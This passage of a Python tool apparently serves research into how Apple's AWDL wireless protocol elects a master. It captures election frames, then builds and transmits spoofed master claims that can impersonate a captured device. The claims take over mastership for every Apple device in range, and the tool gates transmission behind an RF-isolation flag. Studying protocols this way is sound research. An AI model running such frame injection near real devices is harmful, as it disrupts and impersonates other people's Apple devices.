        ("counter_low_metric_low",   max(cur_counter - 20, 0), max(cur_metric - 20, 0)),
        ("counter_equal_metric_high", cur_counter,             cur_metric + 20),
        ("counter_equal_metric_low",  cur_counter,             max(cur_metric - 20, 0)),
    ]

    if not args.rf_isolated_confirmed:
        print("\nDRY RUN (no --rf-isolated-confirmed). Planned schedule:")
        for name, c, m in cells:
            print(f"  {args.dwell:3d}s  {name:<26} counter={c:<10} metric={m}")
        return

    s = open_socket(args.iface)
    rt = build_radiotap()
    src_mac = mac_bytes(args.src_mac) if args.src_mac else pkt["addr2"]
    master_addr = mac_bytes(args.phantom_addr)
    rows = []
    seq = 0
    print("\ncell,start_epoch,end_epoch,counter,metric   "
          "(correlate with adb logcat -v epoch)")
    for name, c, m in cells:
        t0 = time.time()
        t_end = t0 + args.dwell
        while time.time() < t_end:
            elapsed_us = int((time.time() - t0) * 1_000_000)
            frame = build_claim(pkt, fmap, "phantom", c, m, 1,
                                master_addr, src_mac)
            frame = bump_tsf(frame, pkt["tlv_offset_in_frame"] - 16, elapsed_us)
            frame = set_seq(frame, seq)
            s.send(rt + frame)
            seq = (seq + 1) & 0x0FFF
            time.sleep(args.rate_ms / 1000.0)
        t1 = time.time()
        rows.append({"cell": name, "start_epoch": f"{t0:.3f}",
                     "end_epoch": f"{t1:.3f}", "counter": c, "metric": m})
        print(f"{name},{t0:.3f},{t1:.3f},{c},{m}")
        time.sleep(args.gap)

    if args.csv:
        with open(args.csv, "w", newline="") as fh:
            w = csv.DictWriter(fh, fieldnames=list(rows[0].keys()))
            w.writeheader()
            w.writerows(rows)
        print(f"\nwrote {args.csv}")
    print("Read off which cells produced an election in the victim log.\n"
          "counter_high_metric_low winning while counter_low_metric_high loses "
          "means the counter is compared first. The equal-counter cells then "
          "show whether the metric is the tie-break.")


# ---------------------------------------------------------------------------
def main():
    """Parse the command line and dispatch to the chosen subcommand."""
    p = argparse.ArgumentParser(
        description="AWDL master-election observation and injection. Only "
                    "'calibrate' is current; 'listen', 'inject' and 'sweep' "
                    "are superseded by matrix.py, driven by session.py.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__)
    sub = p.add_subparsers(dest="cmd", required=True)

    def common(sp):
        sp.add_argument("--iface", required=True,
                        help="the monitor-mode interface, e.g. wlan1. "
                             "Required, no default. It must already be in "
                             "monitor mode and on the channel under test; this "
                             "tool checks neither.")
        sp.add_argument("--src",
                        help="only consider frames from this sender address. "
                             "Default none, meaning any sender. Set it to pin "
                             "the measurement to one device, which for "
                             "calibrate is essential: values read off one "
                             "device's log must be matched against that same "
                             "device's frames.")

    sp = sub.add_parser("listen",
                        help="passive: dump AWDL election elements. SUPERSEDED "
                             "by matrix.py, which listens as part of every run "
                             "and also prints a room census")
    common(sp)
    sp.add_argument("--duration", type=int, default=0,
                    help="seconds to listen for. Default 0, meaning until "
                         "interrupted with ctrl-c. Set a number for an "
                         "unattended capture.")
    sp.set_defaults(func=cmd_listen)

    sp = sub.add_parser("calibrate",
                        help="derive the election field offsets from values "
                             "read off the receiver's own log. CURRENT: this "
                             "is the subcommand that is not superseded, and "
                             "the one the rest of this component depends on")
    common(sp)
    sp.add_argument("--expect", action="append", default=[],
                    metavar="name=value",
                    help="a value visible in the receiver's own log, e.g. "
                         "counter=203900. Repeatable, and at least one is "
                         "required: with none, there is nothing to match and "
                         "the command exits. Give the counter, the metric and "
                         "the distance together, because a hit that is a "
                         "coincidence for one of them will not be a "
                         "coincidence for all three.")
    sp.add_argument("--duration", type=int, default=30,
                    help="seconds to collect samples for. Default 30. Raise it "
                         "when the devices are idle, because AWDL is nearly "
                         "silent unless a transfer is running.")
    sp.add_argument("--samples", type=int, default=40,
                    help="stop once this many election elements have been "
                         "collected. Default 40. An offset only counts when it "
                         "holds in EVERY sample, so more samples means a "
                         "stricter result; fewer than about ten lets "
                         "coincidences survive.")
    sp.set_defaults(func=cmd_calibrate)

    sp = sub.add_parser("inject",
                        help="transmit election claims. SUPERSEDED by "
                             "matrix.py --variant V0 --transmit, which adds a "
                             "bystander check, a saved copy of the exact "
                             "frame, a run manifest and an offline self-test")
    common(sp)
    sp.add_argument("--map", action="append", default=[],
                    metavar="name=off:width:endian",
                    help="one calibrated field offset, repeatable, e.g. "
                         "v2.master_counter=12:4:little. No default, and the "
                         "command refuses to run without at least one: writing "
                         "into an offset that calibrate has not confirmed is "
                         "the mistake this whole file exists to prevent.")
    sp.add_argument("--mode", choices=["self", "phantom"], default="phantom",
                    help="self: claim to be master, writing our own address "
                         "and hop distance 0. phantom: claim a third, possibly "
                         "non-existent address is master, at hop distance 1. "
                         "Default phantom, because it separates 'the receiver "
                         "believes our claim' from 'the receiver believes our "
                         "address'.")
    sp.add_argument("--phantom-addr", default="c2:86:1a:f9:37:13",
                    help="the address to assert as master in phantom mode. "
                         "Default is a fixed locally administered address, "
                         "fixed rather than random so two runs are comparable. "
                         "Change it only if something in your room uses it.")
    sp.add_argument("--src-mac",
                    help="transmit as this address, 802.11 addr2. Default is "
                         "the template's own sender, which impersonates the "
                         "device the template came from. Set it to an address "
                         "no real device holds so your own frames are "
                         "identifiable in the capture and in the receiver's "
                         "log.")
    sp.add_argument("--counter", type=int,
                    help="the absolute election counter to claim. Default "
                         "none, meaning it is derived from the incumbent's own "
                         "counter plus --counter-delta. Set it only when the "
                         "incumbent's counter cannot be read.")
    sp.add_argument("--counter-delta", type=int, default=100000,
                    help="added to the incumbent's live counter to get ours. "
                         "Default 100000, comfortably winning. Make it "
                         "negative to force the counter to lose, which is what "
                         "isolates the metric as the deciding field.")
    sp.add_argument("--counter-increment", type=int, default=1,
                    help="added to the counter on every transmitted frame, "
                         "mimicking a live master. Default 1. Set it to 0 when "
                         "the counter must be held genuinely fixed: a counter "
                         "that climbs on every frame makes a fixed-counter "
                         "condition untestable, because it climbs past the "
                         "incumbent within a second.")
    sp.add_argument("--metric", type=int,
                    help="the metric to claim. Default none, meaning the "
                         "incumbent's own metric is reused, so the counter is "
                         "the only field that differs. Set it to vary the "
                         "metric deliberately.")
    sp.add_argument("--rate-ms", type=int, default=300,
                    help="milliseconds between transmitted frames. Default "
                         "300. The receiver evicts a peer it has not heard "
                         "from for 96 availability windows, about 1.5 s, so "
                         "anything much slower loses the claim between frames.")
    sp.add_argument("--duration", type=int, default=30,
                    help="seconds to transmit for. Default 30. Longer runs "
                         "affect every Apple device in range for longer.")
    sp.add_argument("--template-seconds", type=int, default=15,
                    help="seconds spent listening for a template frame before "
                         "transmitting. Default 15. Raise it when the devices "
                         "are idle and master indication frames are scarce.")
    sp.add_argument("--dry-run", action="store_true",
                    help="build the frame, print its bytes and both election "
                         "records, and transmit nothing. Off by default. Do "
                         "this first, every time.")
    sp.add_argument("--rf-isolated-confirmed", action="store_true",
                    help="assert that no uninvolved Apple device is in range. "
                         "Off by default, and transmission is refused without "
                         "it, because an accepted claim takes over AWDL "
                         "mastership for every Apple device that hears it. "
                         "Pass it only after checking the room.")
    sp.set_defaults(func=cmd_inject)

    sp = sub.add_parser("sweep",
                        help="vary counter against metric on a schedule. "
                             "SUPERSEDED by matrix.py V10 and V11, which "
                             "settle the same question by making the two "
                             "election records disagree in both directions")
    common(sp)
    sp.add_argument("--map", action="append", default=[],
                    metavar="name=off:width:endian",
                    help="calibrated field offsets, repeatable, exactly as for "
                         "inject. No default, and the command refuses to run "
                         "without at least one.")
    sp.add_argument("--phantom-addr", default="c2:86:1a:f9:37:13",
                    help="the address asserted as master throughout the sweep. "
                         "Default as for inject: fixed, so cells are "
                         "comparable with each other and across runs.")
    sp.add_argument("--src-mac",
                    help="transmit as this address. Default is the template's "
                         "own sender. Same guidance as for inject.")
    sp.add_argument("--delta", type=int, default=100000,
                    help="how far above the incumbent's counter the winning "
                         "cells sit. Default 100000. The losing cells sit 20 "
                         "below, and the metric moves by 20 either way.")
    sp.add_argument("--dwell", type=int, default=20,
                    help="seconds spent transmitting each cell. Default 20, "
                         "long enough for the receiver to react and publish. "
                         "Six cells, so the sweep takes 6 x (dwell + gap).")
    sp.add_argument("--gap", type=int, default=10,
                    help="quiet seconds between cells, so each cell starts "
                         "from a settled state rather than from the tail of "
                         "the previous one. Default 10.")
    sp.add_argument("--rate-ms", type=int, default=300,
                    help="milliseconds between transmitted frames. Default "
                         "300, as for inject and for the same reason.")
    sp.add_argument("--template-seconds", type=int, default=15,
                    help="seconds spent listening for a template frame. "
                         "Default 15.")
    sp.add_argument("--csv",
                    help="write the cell timeline here: cell name, start and "
                         "end epoch, counter and metric. Default none, meaning "
                         "the timeline is printed and not saved. Always give "
                         "it: the epochs are what the receiver's log is "
                         "correlated against, and they are not recoverable "
                         "afterwards.")
    sp.add_argument("--rf-isolated-confirmed", action="store_true",
                    help="assert that no uninvolved Apple device is in range. "
                         "Off by default, and without it the sweep prints its "
                         "planned schedule and transmits nothing, which is the "
                         "safe way to inspect it.")
    sp.set_defaults(func=cmd_sweep)

    args = p.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
